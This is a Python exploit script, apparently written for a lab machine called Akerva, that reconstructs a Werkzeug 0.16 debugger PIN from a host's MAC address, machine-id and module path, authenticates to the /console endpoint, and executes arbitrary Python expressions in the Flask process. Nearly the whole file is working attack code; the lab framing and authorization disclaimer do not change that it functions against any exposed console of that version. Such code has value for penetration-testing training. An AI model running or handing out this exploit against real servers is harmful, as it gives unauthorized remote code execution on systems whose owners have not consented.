#!/usr/bin/env python3
"""
Standalone Werkzeug debug-console driver for the Akerva lab.

Computes the Werkzeug 0.16 PIN from the machine inputs, authenticates with
pinauth, and executes a Python expression in the Flask process (user `aas`).

Examples:
  ./akerva-console.py --target http://<target>:5000 \
      --mac <mac-address> \
      --machine-id <machine-id> \
      --expr "id"

  # use a precomputed PIN
  ./akerva-console.py --target http://<target>:5000 --pin 568-353-346 --expr "id"

The driver prints the expression result. Do not use it against systems without
authorization.
"""
import argparse
import hashlib
import json
import re
import sys
import urllib.parse
import urllib.request


def compute_pin(user, modname, app_name, modfile, mac_int, machine_id):
    def pin(pub, priv):
        h = hashlib.md5()
        for bit in list(pub) + list(priv):
            if not bit:
                continue
            if isinstance(bit, str):
                bit = bit.encode()
            h.update(bit)
        h.update(b"cookiesalt")
        h.update(b"pinsalt")
        num = ("%09d" % int(h.hexdigest(), 16))[:9]
        for gs in (5, 4, 3):
            if len(num) % gs == 0:
                return "-".join(num[x:x + gs].rjust(gs, "0")
                                for x in range(0, len(num), gs))
    return pin([user, modname, app_name, modfile], [str(mac_int), machine_id])


class Console:
    def __init__(self, base, pin):
        self.base = base.rstrip("/")
        self.pin = pin
        self.secret = None
        self.cookie = None

    def _get(self, path, cookie=None):
        req = urllib.request.Request(self.base + path)
        if cookie:
            req.add_header("Cookie", cookie)
        with urllib.request.urlopen(req, timeout=20) as r:
            return r.read().decode("utf-8", "replace"), r.headers

    def login(self):
        html, _ = self._get("/console")
        m = re.search(r'SECRET = "([^"]+)"', html)
        if not m:
            raise RuntimeError("could not read console SECRET")
        self.secret = m.group(1)
        query = urllib.parse.urlencode({
            "__debugger__": "yes", "cmd": "pinauth",
            "pin": self.pin, "s": self.secret,
        })
        body, headers = self._get("/console?" + query)
        if not json.loads(body).get("auth"):
            raise RuntimeError("PIN rejected")
        self.cookie = headers.get("Set-Cookie", "").split(";")[0]

    def run(self, expr):
        if not self.cookie:
            self.login()
        query = urllib.parse.urlencode({
            "__debugger__": "yes", "cmd": expr, "frm": 0, "s": self.secret,
        })
        body, _ = self._get("/console?" + query, cookie=self.cookie)
        m = re.search(r'<span class="string">(.*?)</span>', body, re.S)
        val = m.group(1) if m else body
        return (val.replace("&quot;", '"').replace("&gt;", ">")
                   .replace("&lt;", "<").replace("&amp;", "&"))


def main():
    p = argparse.ArgumentParser()
    p.add_argument("--target", default="http://<target>:5000")
    p.add_argument("--pin", help="precomputed PIN (otherwise computed)")
    p.add_argument("--user", default="aas")
    p.add_argument("--modname", default="flask.app")
    p.add_argument("--app", default="Flask")
    p.add_argument("--modfile",
                   default="/usr/local/lib/python2.7/dist-packages/flask/app.pyc")
    p.add_argument("--mac", help="e.g. <mac-address>")
    p.add_argument("--machine-id")
    p.add_argument("--expr", required=True)
    a = p.parse_args()

    if a.pin:
        pin = a.pin
    else:
        if not (a.mac and a.machine_id):
            p.error("--pin or both --mac and --machine-id are required")
        mac_int = int(a.mac.replace(":", ""), 16)
        pin = compute_pin(a.user, a.modname, a.app, a.modfile, mac_int, a.machine_id)

    c = Console(a.target, pin)
    print(c.run(a.expr))


if __name__ == "__main__":
    main()